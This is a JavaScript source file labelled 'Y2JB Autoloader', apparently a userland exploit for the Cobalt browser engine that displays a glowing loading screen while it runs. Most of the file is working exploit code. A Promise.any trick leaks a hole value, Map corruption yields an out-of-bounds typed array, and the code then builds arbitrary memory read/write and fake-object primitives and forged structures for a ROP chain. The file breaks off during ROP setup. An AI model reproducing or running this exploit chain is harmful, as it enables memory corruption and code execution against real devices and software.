/*
    Copyright (C) 2025 Gezine
    
    This software may be modified and distributed under the terms
    of the MIT license.  See the LICENSE file for details.
*/

const autoloader_version = "@@VERSION@@";



async function load_localscript(src) {
    return new Promise((resolve, reject) => {
        const script = document.createElement('script');
        script.src = src;
        script.onload = resolve;
        script.onerror = reject;
        document.head.appendChild(script);
    });
}

function compare_version(a, b) {
    if (!a || !b) return 0;
    const aParts = a.split('.').map(Number);
    const bParts = b.split('.').map(Number);
    const amaj = aParts[0] || 0;
    const amin = aParts[1] || 0;
    const bmaj = bParts[0] || 0;
    const bmin = bParts[1] || 0;
    return amaj === bmaj ? amin - bmin : amaj - bmaj;
}
    
function get_cobalt_buildnumber() {
    const match = navigator.userAgent.match(/Cobalt\/([\w.]+)-/);
    if (!match) return null;
    
    const parts = match[1].split('.');
    return parts[parts.length - 1];
}

(async function() {
    await load_localscript('global.js');
})();


const baseWidth = 1920;
const baseHeight = 1080;
const scale = window.innerWidth / baseWidth;

let outputElement = null;
// hack for scrolling messages
let maxLines = 56;
const fontSize = Math.floor((baseHeight / maxLines * 0.85) * scale);
const leftPadding = Math.floor((baseWidth * 0.005) * scale);
const topPadding = Math.floor((baseHeight * 0.005) * scale);

async function log(msg) {
    let message = String(msg);
    if (!outputElement) {
        outputElement = document.getElementById('output');
        if (!outputElement) {
            outputElement = document.createElement('div');
            outputElement.id = 'output';
            document.body.appendChild(outputElement);
        }
        outputElement.style.paddingLeft = leftPadding + 'px';
        outputElement.style.paddingTop = topPadding + 'px'; 
    }
    
    const lines = message.split('\n');
    lines.forEach(line => {
        let lineDiv = document.createElement('div');
        lineDiv.textContent = line === '' ? '\u00A0' : line;
        lineDiv.style.fontSize = fontSize + 'px';
        
        outputElement.appendChild(lineDiv);
    });
    
    while (outputElement.children.length > maxLines) {
        outputElement.removeChild(outputElement.children[0]);
    }

    await new Promise(resolve => {
        requestAnimationFrame(() => {
            setTimeout(resolve, 1);
        });
    });
}

function toHex(num) {
    return '0x' + BigInt(num).toString(16).padStart(16, '0');
}

function trigger() {
    let v1;
    function f0(v4) {
        v4(() => { }, v5 => {
            v1 = v5.errors;
        });
    }
    f0.resolve = function (v6) {
        return v6;
    };
    let v3 = {
        then(v7, v8) {
            v8();
        }
    };
    Promise.any.call(f0, [v3]);
    return v1[1];
}

(async function() {
    const original_log = window.log || log;
    window.log = async function(msg) {
        if (typeof msg === 'string' && (msg.includes("[ERROR]") || msg.includes("[-]"))) {
            if (typeof window.hideUI === 'function') window.hideUI();
        }
        if (typeof original_log === 'function') {
            return await original_log(msg);
        }
    };

    // Y2JB NEXUS GLOWING GREEN UI
    window.autoloader_ui = function() {
        if (document.getElementById("autoloader_ui")) {
            const existing_ui = document.getElementById("autoloader_ui");
            existing_ui.parentNode.removeChild(existing_ui);
        }

        const baseWidth = 1920;
        const baseHeight = 1080;
        const scale = window.innerWidth / baseWidth;

        const autoloader_ui = document.createElement("div");
        autoloader_ui.id = "autoloader_ui";
        autoloader_ui.style.position = "fixed";
        autoloader_ui.style.top = "0px";
        autoloader_ui.style.left = "0px";
        autoloader_ui.style.width = baseWidth + "px";
        autoloader_ui.style.height = baseHeight + "px";
        autoloader_ui.style.transform = "scale(" + scale + ")";
        autoloader_ui.style.transformOrigin = "top left";
        autoloader_ui.style.zIndex = "9999";
        autoloader_ui.style.backgroundColor = "#031a12";
        autoloader_ui.style.backgroundImage = "radial-gradient(circle at 50% 58%, rgba(0,255,136,0.38) 0%, rgba(0,120,70,0.28) 35%, rgba(2,22,16,0.95) 70%, rgba(0,0,0,1) 100%)";
        autoloader_ui.style.overflow = "hidden";
        autoloader_ui.style.fontFamily = "monospace";
        autoloader_ui.style.color = "#d8ffe8";

        const grid = document.createElement("div");
        grid.style.position = "absolute";
        grid.style.top = "0";
        grid.style.left = "0";
        grid.style.width = "100%";
        grid.style.height = "100%";
        grid.style.backgroundImage = "linear-gradient(rgba(0,255,136,0.14) 1px, transparent 1px), linear-gradient(90deg, rgba(0,255,136,0.14) 1px, transparent 1px)";
        grid.style.backgroundSize = "64px 64px";
        grid.style.opacity = "0.7";
        grid.style.pointerEvents = "none";
        autoloader_ui.appendChild(grid);

        const glowRing = document.createElement("div");
        glowRing.style.position = "absolute";
        glowRing.style.left = "50%";
        glowRing.style.top = "64%";
        glowRing.style.width = "820px";
        glowRing.style.height = "820px";
        glowRing.style.marginLeft = "-410px";
        glowRing.style.marginTop = "-410px";
        glowRing.style.borderRadius = "50%";
        glowRing.style.border = "4px solid rgba(0,255,136,0.55)";
        glowRing.style.boxShadow = "0 0 80px rgba(0,255,136,0.55), inset 0 0 90px rgba(0,255,136,0.45)";
        autoloader_ui.appendChild(glowRing);

        const innerRing = document.createElement("div");
        innerRing.style.position = "absolute";
        innerRing.style.left = "50%";
        innerRing.style.top = "64%";
        innerRing.style.width = "520px";
        innerRing.style.height = "520px";
        innerRing.style.marginLeft = "-260px";
        innerRing.style.marginTop = "-260px";
        innerRing.style.borderRadius = "50%";
        innerRing.style.border = "3px dashed rgba(0,255,136,0.65)";
        innerRing.style.boxShadow = "0 0 40px rgba(0,255,136,0.5)";
        autoloader_ui.appendChild(innerRing);

        const leftStatus = document.createElement("div");
        leftStatus.textContent = "◉ SYSTEM: ONLINE";
        leftStatus.style.position = "absolute";
        leftStatus.style.top = "34px";
        leftStatus.style.left = "56px";
        leftStatus.style.color = "#00ff88";
        leftStatus.style.fontSize = "28px";
        leftStatus.style.textShadow = "0 0 14px #00ff88";
        autoloader_ui.appendChild(leftStatus);

        const rightStatus = document.createElement("div");
        rightStatus.textContent = "NEXUS CORE ACTIVE ◉";
        rightStatus.style.position = "absolute";
        rightStatus.style.top = "34px";
        rightStatus.style.right = "56px";
        rightStatus.style.color = "#00ff88";
        rightStatus.style.fontSize = "28px";
        rightStatus.style.textShadow = "0 0 14px #00ff88";
        autoloader_ui.appendChild(rightStatus);

        const header = document.createElement("div");
        header.style.position = "relative";
        header.style.textAlign = "center";
        header.style.marginTop = "64px";
        header.style.zIndex = "2";

        const badge = document.createElement("div");
        badge.textContent = "Y2JB";
        badge.style.display = "inline-block";
        badge.style.backgroundColor = "#ff1e2d";
        badge.style.color = "#ffffff";
        badge.style.fontWeight = "bold";
        badge.style.fontSize = "54px";
        badge.style.padding = "10px 46px";
        badge.style.borderRadius = "34px";
        badge.style.boxShadow = "0 0 40px rgba(255,30,45,0.8)";
        header.appendChild(badge);

        const title = document.createElement("div");
        title.textContent = "Autoloader";
        title.style.fontSize = "74px";
        title.style.fontWeight = "bold";
        title.style.color = "#ffffff";
        title.style.lineHeight = "1.05";
        title.style.marginTop = "10px";
        title.style.textShadow = "0 0 20px rgba(0,255,136,0.4)";
        header.appendChild(title);

        const nexusTag = document.createElement("div");
        nexusTag.textContent = "[ NEXUS ]";
        nexusTag.style.fontFamily = "monospace";
        nexusTag.style.fontSize = "64px";
        nexusTag.style.fontWeight = "bold";
        nexusTag.style.letterSpacing = "8px";
        nexusTag.style.color = "#39ff88";
        nexusTag.style.marginTop = "6px";
        nexusTag.style.textShadow = "0 0 26px #39ff88";
        header.appendChild(nexusTag);

        autoloader_ui.appendChild(header);

        const logWrapper = document.createElement("div");
        logWrapper.id = "logWrapper";
        logWrapper.style.position = "relative";
        logWrapper.style.width = "1060px";
        logWrapper.style.height = "410px";
        logWrapper.style.margin = "22px auto 0 auto";
        logWrapper.style.padding = "18px 24px";
        logWrapper.style.backgroundColor = "rgba(2, 26, 18, 0.82)";
        logWrapper.style.border = "3px solid #22ff77";
        logWrapper.style.borderRadius = "22px";
        logWrapper.style.boxShadow = "0 0 40px rgba(34,255,119,0.55), inset 0 0 30px rgba(0,255,136,0.22)";
        logWrapper.style.color = "#e8fff3";
        logWrapper.style.fontFamily = "monospace";
        logWrapper.style.fontSize = "24px";
        logWrapper.style.lineHeight = "1.3";
        logWrapper.style.overflow = "hidden";
        logWrapper.style.overflowY = "scroll";
        logWrapper.style.zIndex = "2";
        autoloader_ui.appendChild(logWrapper);

        const logContainer = document.createElement("div");
        logContainer.id = "logContainer";
        logContainer.style.position = "absolute";
        logContainer.style.bottom = "0px";
        logContainer.style.left = "0px";
        logContainer.style.padding = "16px 24px";
        logWrapper.appendChild(logContainer);

        const progressBarContainer = document.createElement("div");
        progressBarContainer.style.position = "relative";
        progressBarContainer.style.width = "760px";
        progressBarContainer.style.height = "84px";
        progressBarContainer.style.margin = "26px auto 0 auto";
        progressBarContainer.style.backgroundColor = "rgba(4, 34, 24, 0.9)";
        progressBarContainer.style.border = "3px solid #22ff77";
        progressBarContainer.style.borderRadius = "18px";
        progressBarContainer.style.boxShadow = "0 0 30px rgba(34,255,119,0.55)";
        progressBarContainer.style.overflow = "hidden";
        progressBarContainer.style.zIndex = "2";
        autoloader_ui.appendChild(progressBarContainer);

        const progressBar = document.createElement("div");
        progressBar.id = "progressBar";
        progressBar.style.width = "100%";
        progressBar.style.height = "100%";
        progressBar.style.backgroundColor = "#00e676";
        progressBar.style.boxShadow = "0 0 30px #00e676";
        progressBar.style.transformOrigin = "left";
        progressBar.style.transform = "scaleX(0)";
        progressBarContainer.appendChild(progressBar);

        const progressLabel = document.createElement("div");
        progressLabel.id = "progressLabel";
        progressLabel.textContent = "Loading...";
        progressLabel.style.position = "absolute";
        progressLabel.style.top = "50%";
        progressLabel.style.left = "50%";
        progressLabel.style.transform = "translate(-50%, -50%)";
        progressLabel.style.color = "#ffffff";
        progressLabel.style.fontSize = "36px";
        progressLabel.style.fontWeight = "bold";
        progressLabel.style.textShadow = "0 0 12px #00ff88";
        progressLabel.style.zIndex = "2";
        progressBarContainer.appendChild(progressLabel);

        document.body.appendChild(autoloader_ui);
    };

    window.updateProgress = function(percent, message="Loading...") {
        const progressBar = document.getElementById("progressBar");
        if (progressBar) {
            progressBar.style.transform = 'scaleX(' + Math.max(0, Math.min(100, percent)) / 100 + ')';
        }
        const progressLabel = document.getElementById("progressLabel");
        if (progressLabel) {
            progressLabel.textContent = message;
        }
        window.uiLog(message, "warning");
    };

    window.uiLog = function(message, type="info") {
        if (typeof message === 'string' && (message.includes("[ERROR]") || message.includes("[-]"))) {
            if (typeof window.hideUI === 'function') window.hideUI();
        }
        const logContainer = document.getElementById("logContainer");
        if (logContainer) {
            const logEntry = document.createElement("div");
            if (type === "error") {
                logEntry.style.color = "#ff5c6c";
            } else if (type === "success") {
                logEntry.style.color = "#5dff9b";
            } else if (type === "warning") {
                logEntry.style.color = "#ffe66d";
            } else {
                logEntry.style.color = "#e8fff3";
            }
            logEntry.textContent = message;
            logContainer.appendChild(logEntry);
            if (logContainer.childElementCount > 14) {
                logContainer.removeChild(logContainer.firstChild);
            }
            const logWrapper = document.getElementById("logWrapper");
            if (logWrapper) {
                logWrapper.scrollTop = logWrapper.scrollHeight;
            }
        }
    };

    window.hideUI = function() {
        if (document.getElementById("autoloader_ui")) {
            const existing_ui = document.getElementById("autoloader_ui");
            existing_ui.parentNode.removeChild(existing_ui);
        }
    };

    try {
        if (typeof window.autoloader_ui === 'function') {
            window.autoloader_ui();
            window.uiLog("Y2JB Autoloader " + autoloader_version + " [NEXUS]", "success");
            window.updateProgress(0, "Running userland exploit...");
        }
        await log('Starting Exploit');
        
        await gc();
        await gc();
        await gc();
        await gc();
        
        let hole = trigger();
        
        for (let i = 0; i < 0x10; i++) {
            map1 = new Map();
            map1.set(1, 1);
            map1.set(hole, 1);
            map1.delete(hole);
            map1.delete(hole);
            map1.delete(1);
            oob_arr = new BigUint64Array([0x4141414141414141n]);
        }
        
        victim_arr = new BigUint64Array([0x4343434343434343n, 0x4343434343434343n]);
        obj_arr = [{}, {}];

        map1.set(0x1e, -1);
        gc();
        map1.set(0x0, 0x1);
        
        await log ("oob_arr length : " + toHex(oob_arr.length));
        
        const oob_arr_before = [];
        for (let i = 0; i < 100; i++) {
            oob_arr_before[i] = oob_arr[i];
        }
        
        obj_arr[0] = 0x1n;

        let obj_arr_offset = -1;
        for (let i = 0; i < 100; i++) {
            if (oob_arr[i] !== oob_arr_before[i]) {
                obj_arr_offset = i;
                break;
            }
        }
        
        if (obj_arr_offset === -1) {
            throw new Error("Failed to get unstable primitive");
        }
        
        await log("Unstable primitive achieved");
        
        function addrof_unstable(obj) {
            const obj_arr_org_value = oob_arr[obj_arr_offset];
            obj_arr[0] = obj;
            const addr = oob_arr[obj_arr_offset] - 1n;
            oob_arr[obj_arr_offset] = obj_arr_org_value;
            return addr;
        }
        
        function read64_unstable(addr) {
            const victim_arr_org_base = oob_arr[33];
            oob_arr[33] = addr - 0xfn;
            const value = victim_arr[0];
            oob_arr[33] = victim_arr_org_base;
            return value;
        }
        
        function write64_unstable(addr, value) {
            const victim_arr_org_base = oob_arr[33];
            oob_arr[33] = addr - 0xfn;
            victim_arr[0] = value;
            oob_arr[33] = victim_arr_org_base;
        }
        
        function create_fakeobj_unstable(addr) {
            const obj_arr_org_value = oob_arr[obj_arr_offset];
            oob_arr[obj_arr_offset] = addr + 1n;
            const fake_obj = obj_arr[0];
            oob_arr[obj_arr_offset] = obj_arr_org_value;
            return fake_obj;
        }                
        
        const stable_array = new Array(0x10000);
        for (let i = 0; i < stable_array.length; i++) {
            stable_array[i] = {};
        }
                        
        const double_template = new Array(0x10);
        double_template.fill(3.14);
        const double_template_addr = addrof_unstable(double_template);
        const double_elements_addr = read64_unstable(double_template_addr + 0x10n) - 1n;
        const fixed_double_array_map = read64_unstable(double_elements_addr + 0x00n);
        
        const stable_array_addr = addrof_unstable(stable_array);
        const stable_elements_addr = read64_unstable(stable_array_addr + 0x10n) - 1n;
        
        write64_unstable(stable_elements_addr + 0x00n, fixed_double_array_map);
        
        const template_biguint = new BigUint64Array(64);
        const template_biguint_addr = addrof_unstable(template_biguint);
        const template_biguint_elements = read64_unstable(template_biguint_addr + 0x10n) - 1n;
        
        const biguint_map = read64_unstable(template_biguint_addr + 0x00n);
        const biguint_props = read64_unstable(template_biguint_addr + 0x08n);
        const biguint_elem_map = read64_unstable(template_biguint_elements + 0x00n);
        const biguint_elem_len = read64_unstable(template_biguint_elements + 0x08n);
        
        const template_small = new BigUint64Array(8);
        const template_small_addr = addrof_unstable(template_small);
        const template_small_buffer_addr = read64_unstable(template_small_addr + 0x18n) - 1n;
        const template_small_elements_addr = read64_unstable(template_small_addr + 0x10n) - 1n;
        
        const small_map = read64_unstable(template_small_addr + 0x00n);
        const small_props = read64_unstable(template_small_addr + 0x08n);
        const small_elem_map = read64_unstable(template_small_elements_addr + 0x00n);
        const small_elem_length_field = read64_unstable(template_small_elements_addr + 0x08n);
        
        const small_buffer_map = read64_unstable(template_small_buffer_addr + 0x00n);
        const small_buffer_props = read64_unstable(template_small_buffer_addr + 0x08n);
        const small_buffer_elements = read64_unstable(template_small_buffer_addr + 0x10n);
        const small_buffer_bit_field = read64_unstable(template_small_buffer_addr + 0x30n);
        
        const template_buffer = new ArrayBuffer(1024);
        const template_buffer_addr = addrof_unstable(template_buffer);
        const template_buffer_elements = read64_unstable(template_buffer_addr + 0x10n) - 1n;
        
        const buffer_map = read64_unstable(template_buffer_addr + 0x00n);
        const buffer_props = read64_unstable(template_buffer_addr + 0x08n);
        const buffer_elem_map = read64_unstable(template_buffer_elements + 0x00n);
        const buffer_elem_len = read64_unstable(template_buffer_elements + 0x08n);
        
        const template_array = [{}, {}];
        const template_array_addr = addrof_unstable(template_array);
        const template_array_elements_addr = read64_unstable(template_array_addr + 0x10n) - 1n;
        
        const array_map = read64_unstable(template_array_addr + 0x00n);
        const array_props = read64_unstable(template_array_addr + 0x08n);
        const array_elem_map = read64_unstable(template_array_elements_addr + 0x00n);
        
        const heap_number = 1.1;
        const heap_number_addr = addrof_unstable(heap_number);
        const heap_number_map = read64_unstable(heap_number_addr);
        
        const base = stable_elements_addr + 0x2000n;
        
        const fake_rw_data = base + 0x0000n;
        const fake_array_elements_data = fake_rw_data + 0x0000n;
        
        const fake_arr2_obj = base + 0x0100n;
        const fake_arr2_elements = base + 0x0150n;
        const fake_rw2_data = base + 0x0200n;
        
        const fake_bc_base = base + 0x0400n;
        const fake_bc_buffer = fake_bc_base + 0x00n;
        const fake_bc_elements = fake_bc_base + 0x48n;
        const fake_bc_data = fake_bc_base + 0x58n;
        const fake_bc_obj = fake_bc_base + 0x98n;
        
        const fake_frame_base = base + 0x0600n;
        const fake_frame_buffer = fake_frame_base + 0x00n;
        const fake_frame_elements = fake_frame_base + 0x48n;
        const fake_frame_data = fake_frame_base + 0x58n;
        const fake_frame_obj = fake_frame_base + 0x98n;
        
        const fake_buffer_rw2_obj = base + 0x0800n;
        const fake_buffer_rw2_elements = base + 0x0850n;
        
        const fake_buffer_rw_obj = base + 0x1000n;
        const fake_buffer_rw_elements = base + 0x1050n;
        const fake_array_obj = base + 0x1100n;
        const fake_rw_obj = base + 0x1200n;
        const fake_rw_elements = base + 0x1250n;
        
        const fake_rop_chain_data = base + 0x2000n;
        const fake_rop_chain_buffer_obj = base + 0x3000n;
        const fake_rop_chain_buffer_elements = base + 0x3050n;
        const fake_rop_chain_obj = base + 0x3100n;
        const fake_rop_chain_elements = base + 0x3150n;
        
        const fake_return_value_elements = base + 0x4000n;
        const fake_return_value_buffer_obj = base + 0x4100n;
        const fake_return_value_buffer_elements = base + 0x4150n;
        const fake_return_value_obj = base + 0x4200n;
        
        write64_unstable(fake_array_elements_data + 0x00n, array_elem_map);
        write64_unstable(fake_array_elements_data + 0x08n, 0x0000001000000000n);
        
        for (let i = 0n; i < 16n; i++) {
            write64_unstable(fake_array_elements_data + 0x10n + i * 8n, 0n);
        }
        
        write64_unstable(fake_array_obj + 0x00n, array_map);
        write64_unstable(fake_array_obj + 0x08n, array_props);
        write64_unstable(fake_array_obj + 0x10n, fake_array_elements_data + 1n);
        write64_unstable(fake_array_obj + 0x18n, 0x0000001000000000n);
        
        write64_unstable(fake_buffer_rw_elements + 0x00n, buffer_elem_map);
        write64_unstable(fake_buffer_rw_elements + 0x08n, buffer_elem_len);
        
        write64_unstable(fake_buffer_rw_obj + 0x00n, buffer_map);
        write64_unstable(fake_buffer_rw_obj + 0x08n, buffer_props);
        write64_unstable(fake_buffer_rw_obj + 0x10n, fake_buffer_rw_elements + 1n);
        write64_unstable(fake_buffer_rw_obj + 0x18n, 0x1000n);
        write64_unstable(fake_buffer_rw_obj + 0x20n, fake_rw_data);
        write64_unstable(fake_buffer_rw_obj + 0x28n, 0n);
        write64_unstable(fake_buffer_rw_obj + 0x30n, 0n);
        
        write64_unstable(fake_buffer_rw2_elements + 0x00n, buffer_elem_map);
        write64_unstable(fake_buffer_rw2_elements + 0x08n, buffer_elem_len);
        
        write64_unstable(fake_buffer_rw2_obj + 0x00n, buffer_map);
        write64_unstable(fake_buffer_rw2_obj + 0x08n, buffer_props);
        write64_unstable(fake_buffer_rw2_obj + 0x10n, fake_buffer_rw2_elements + 1n);
        write64_unstable(fake_buffer_rw2_obj + 0x18n, 0x200n);
        write64_unstable(fake_buffer_rw2_obj + 0x20n, fake_rw2_data);
        write64_unstable(fake_buffer_rw2_obj + 0x28n, 0n);
        write64_unstable(fake_buffer_rw2_obj + 0x30n, 0n);
        
        write64_unstable(fake_arr2_elements + 0x00n, biguint_elem_map);
        write64_unstable(fake_arr2_elements + 0x08n, biguint_elem_len);
        
        write64_unstable(fake_arr2_obj + 0x00n, biguint_map);
        write64_unstable(fake_arr2_obj + 0x08n, biguint_props);
        write64_unstable(fake_arr2_obj + 0x10n, fake_arr2_elements + 1n);
        write64_unstable(fake_arr2_obj + 0x18n, fake_buffer_rw2_obj + 1n);
        write64_unstable(fake_arr2_obj + 0x20n, 0n);
        write64_unstable(fake_arr2_obj + 0x28n, 0x200n);
        write64_unstable(fake_arr2_obj + 0x30n, 0x40n);
        write64_unstable(fake_arr2_obj + 0x38n, fake_rw2_data);
        write64_unstable(fake_arr2_obj + 0x40n, 0n);
        
        write64_unstable(fake_rw_elements + 0x00n, biguint_elem_map);
        write64_unstable(fake_rw_elements + 0x08n, biguint_elem_len);
        
        write64_unstable(fake_rw_obj + 0x00n, biguint_map);
        write64_unstable(fake_rw_obj + 0x08n, biguint_props);
        write64_unstable(fake_rw_obj + 0x10n, fake_rw_elements + 1n);
        write64_unstable(fake_rw_obj + 0x18n, fake_buffer_rw_obj + 1n);
        write64_unstable(fake_rw_obj + 0x20n, 0n);
        write64_unstable(fake_rw_obj + 0x28n, 0x1000n);
        write64_unstable(fake_rw_obj + 0x30n, 0x200n);
        write64_unstable(fake_rw_obj + 0x38n, fake_rw_data);
        write64_unstable(fake_rw_obj + 0x40n, 0n);
        
        write64_unstable(fake_bc_buffer + 0x00n, small_buffer_map);
        write64_unstable(fake_bc_buffer + 0x08n, small_buffer_props);
        write64_unstable(fake_bc_buffer + 0x10n, small_buffer_elements);
        write64_unstable(fake_bc_buffer + 0x18n, 0x40n);
        write64_unstable(fake_bc_buffer + 0x20n, 0n);
        write64_unstable(fake_bc_buffer + 0x28n, 0n);
        write64_unstable(fake_bc_buffer + 0x30n, small_buffer_bit_field);
        
        write64_unstable(fake_bc_buffer + 0x38n, 0n);
        write64_unstable(fake_bc_buffer + 0x40n, 0n);
        
        write64_unstable(fake_bc_elements + 0x00n, small_elem_map);
        write64_unstable(fake_bc_elements + 0x08n, small_elem_length_field);
        
        write64_unstable(fake_bc_obj + 0x00n, small_map);
        write64_unstable(fake_bc_obj + 0x08n, small_props);
        write64_unstable(fake_bc_obj + 0x10n, fake_bc_elements + 1n);
        write64_unstable(fake_bc_obj + 0x18n, fake_bc_buffer + 1n);
        write64_unstable(fake_bc_obj + 0x20n, 0n);
        write64_unstable(fake_bc_obj + 0x28n, 0x40n);
        write64_unstable(fake_bc_obj + 0x30n, 0x8n);
        write64_unstable(fake_bc_obj + 0x38n, 0xfn);
        write64_unstable(fake_bc_obj + 0x40n, fake_bc_elements + 1n);
        
        write64_unstable(fake_frame_buffer + 0x00n, small_buffer_map);
        write64_unstable(fake_frame_buffer + 0x08n, small_buffer_props);
        write64_unstable(fake_frame_buffer + 0x10n, small_buffer_elements);
        write64_unstable(fake_frame_buffer + 0x18n, 0x40n);
        write64_unstable(fake_frame_buffer + 0x20n, 0n);
        write64_unstable(fake_frame_buffer + 0x28n, 0n);
        write64_unstable(fake_frame_buffer + 0x30n, small_buffer_bit_field);
        
        write64_unstable(fake_frame_buffer + 0x38n, 0n);
        write64_unstable(fake_frame_buffer + 0x40n, 0n);
        
        write64_unstable(fake_frame_elements + 0x00n, small_elem_map);
        write64_unstable(fake_frame_elements + 0x08n, small_elem_length_field);
        
        write64_unstable(fake_frame_obj + 0x00n, heap_number_map);
        write64_unstable(fake_frame_obj + 0x08n, small_props);
        write64_unstable(fake_frame_obj + 0x10n, fake_frame_elements + 1n);
        write64_unstable(fake_frame_obj + 0x18n, fake_frame_buffer + 1n);
        write64_unstable(fake_frame_obj + 0x20n, 0n);
        write64_unstable(fake_frame_obj + 0x28n, 0x40n);
        write64_unstable(fake_frame_obj + 0x30n, 0x8n);
        write64_unstable(fake_frame_obj + 0x38n, 0xfn);
        write64_unstable(fake_frame_obj + 0x40n, fake_frame_elements + 1n);
        
        for (let i = 0n; i < 0x40n; i += 8n) {
            write64_unstable(fake_bc_data + i, 0n);
            write64_unstable(fake_frame_data + i, 0n);
        }
        
        write64_unstable(fake_rop_chain_elements + 0x00n, biguint_elem_map);
        write64_unstable(fake_rop_chain_elements + 0x08n, biguint_elem_len);
        
        write64_unstable(fake_rop_chain_buffer_elements + 0x00n, buffer_elem_map);
        write64_unstable(fake_rop_chain_buffer_elements + 0x08n, buffer_elem_len);
        
        write64_unstable(fake_rop_chain_buffer_obj + 0x00n, buffer_map);
        write64_unstable(fake_rop_chain_buffer_obj + 0x08n, buffer_props);
        write64_unstable(fake_rop_chain_buffer_obj + 0x10n, fake_rop_chain_buffer_elements + 1n);
        write64_unstable(fake_rop_chain_buffer_obj + 0x18n, 0x800n);
        write64_unstable(fake_rop_chain_buffer_obj + 0x20n, fake_rop_chain_data);
        write64_unstable(fake_rop_chain_buffer_obj + 0x28n, 0n);
        write64_unstable(fake_rop_chain_buffer_obj + 0x30n, 0n);
        
        write64_unstable(fake_rop_chain_obj + 0x00n, biguint_map);
        write64_unstable(fake_rop_chain_obj + 0x08n, biguint_props);
        write64_unstable(fake_rop_chain_obj + 0x10n, fake_rop_chain_elements + 1n);
        write64_unstable(fake_rop_chain_obj + 0x18n, fake_rop_chain_buffer_obj + 1n);
        write64_unstable(fake_rop_chain_obj + 0x20n, 0n);
        write64_unstable(fake_rop_chain_obj + 0x28n, 0x800n);
        write64_unstable(fake_rop_chain_obj + 0x30n, 0x100n);
        write64_unstable(fake_rop_chain_obj + 0x38n, fake_rop_chain_data);
        write64_unstable(fake_rop_chain_obj + 0x40n, 0n);
        
        write64_unstable(fake_return_value_elements + 0x00n, small_elem_map);
        write64_unstable(fake_return_value_elements + 0x08n, small_elem_length_field);
        
        write64_unstable(fake_return_value_buffer_elements + 0x00n, buffer_elem_map);
        write64_unstable(fake_return_value_buffer_elements + 0x08n, buffer_elem_len);
        
        write64_unstable(fake_return_value_buffer_obj + 0x00n, small_buffer_map);
        write64_unstable(fake_return_value_buffer_obj + 0x08n, small_buffer_props);
        write64_unstable(fake_return_value_buffer_obj + 0x10n, small_buffer_elements);
        write64_unstable(fake_return_value_buffer_obj + 0x18n, 0x40n);
        write64_unstable(fake_return_value_buffer_obj + 0x20n, 0n);
        write64_unstable(fake_return_value_buffer_obj + 0x28n, 0n);
        write64_unstable(fake_return_value_buffer_obj + 0x30n, small_buffer_bit_field);
        
        write64_unstable(fake_return_value_obj + 0x00n, small_map);
        write64_unstable(fake_return_value_obj + 0x08n, small_props);
        write64_unstable(fake_return_value_obj + 0x10n, fake_return_value_elements + 1n);
        write64_unstable(fake_return_value_obj + 0x18n, fake_return_value_buffer_obj + 1n);
        write64_unstable(fake_return_value_obj + 0x20n, 0n);
        write64_unstable(fake_return_value_obj + 0x28n, 0x40n);
        write64_unstable(fake_return_value_obj + 0x30n, 0x8n);
        write64_unstable(fake_return_value_obj + 0x38n, 0xfn);
        write64_unstable(fake_return_value_obj + 0x40n, fake_return_value_elements + 1n);
        
        const fake_rw = create_fakeobj_unstable(fake_rw_obj);
        const fake_arr2 = create_fakeobj_unstable(fake_arr2_obj);
        const fake_array = create_fakeobj_unstable(fake_array_obj);
        
        const arr2_external_offset = Number((fake_arr2_obj + 0x38n - fake_rw_data) / 8n);
        const fake_array_slot0_offset = Number((fake_array_elements_data + 0x10n - fake_rw_data) / 8n);
        
        addrof = function(obj) {
            const arr_elements_org = fake_rw[fake_array_slot0_offset];
            fake_array[0] = obj;
            const addr = fake_rw[fake_array_slot0_offset] - 1n;
            fake_rw[fake_array_slot0_offset] = arr_elements_org;
            return addr;
        }
        
        read64 = function(addr) {
            const arr2_external_org = fake_rw[arr2_external_offset];
            fake_rw[arr2_external_offset] = addr;
            const value = fake_arr2[0];
            fake_rw[arr2_external_offset] = arr2_external_org;
            return value;
        }
        
        write64 = function(addr, value) {
            const arr2_external_org = fake_rw[arr2_external_offset];
            fake_rw[arr2_external_offset] = addr;
            fake_arr2[0] = value;
            fake_rw[arr2_external_offset] = arr2_external_org;
        }
        
        create_fakeobj = function(addr) {
            const arr_elements_org = fake_rw[fake_array_slot0_offset];
            fake_rw[fake_array_slot0_offset] = addr + 1n;
            const fake_obj = fake_array[0];
            fake_rw[fake_array_slot0_offset] = arr_elements_org;
            return fake_obj;
        }                

        read8 = function(addr) {
            const qword = read64(addr & ~7n);
            const byte_offset = Number(addr & 7n);
            return (qword >> BigInt(byte_offset * 8)) & 0xFFn;
        }

        write8 = function(addr, value) {
            const qword = read64(addr & ~7n);
            const byte_offset = Number(addr & 7n);
            const mask = 0xFFn << BigInt(byte_offset * 8);
            const new_qword = (qword & ~mask) | ((BigInt(value) & 0xFFn) << BigInt(byte_offset * 8));
            write64(addr & ~7n, new_qword);
        }

        read16 = function(addr) {
            const qword = read64(addr & ~7n);
            const byte_offset = Number(addr & 7n);
            return (qword >> BigInt(byte_offset * 8)) & 0xFFFFn;
        }
        
        write16 = function(addr, value) {
            const qword = read64(addr & ~7n);
            const byte_offset = Number(addr & 7n);
            const mask = 0xFFFFn << BigInt(byte_offset * 8);
            const new_qword = (qword & ~mask) | ((BigInt(value) & 0xFFFFn) << BigInt(byte_offset * 8));
            write64(addr & ~7n, new_qword);
        }
        
        read32 = function(addr) {
            const qword = read64(addr & ~7n);
            const byte_offset = Number(addr & 7n);
            return (qword >> BigInt(byte_offset * 8)) & 0xFFFFFFFFn;
        }

        write32 = function(addr, value) {
            const qword = read64(addr & ~7n);
            const byte_offset = Number(addr & 7n);
            const mask = 0xFFFFFFFFn << BigInt(byte_offset * 8);
            const new_qword = (qword & ~mask) | ((BigInt(value) & 0xFFFFFFFFn) << BigInt(byte_offset * 8));
            write64(addr & ~7n, new_qword);
        }
        
        get_backing_store = function(typed_array) {
            const obj_addr = addrof(typed_array);
            const external = read64(obj_addr + 0x38n);
            const base = read64(obj_addr + 0x40n);
            return base + external;
        }
        
        malloc = function(size) {
            const buffer = new ArrayBuffer(Number(size));
            const buffer_addr = addrof(buffer);
            const backing_store = read64(buffer_addr + 0x20n);
            allocated_buffers.push(buffer);
            return backing_store;
        }
        
        await log("Stable primitive achieved");
        await log("Setting up ROP...");
        
        pwn = function(x) {
            let dummy1 = x + 1;
            let dummy2 = x + 2;
            let dummy3 = x + 3;
            let dummy4 = x + 4;
            let dummy5 = x + 5;
            return x;
        }
        
        pwn(1);
        
        get_bytecode_addr = function() {
            const pwn_addr = addrof(pwn);
            const sfi_addr = read64(pwn_addr + 0x18n) - 1n;
            const bytecode_addr = read64(sfi_addr + 0x8n) - 1n;
            return bytecode_addr;
        }
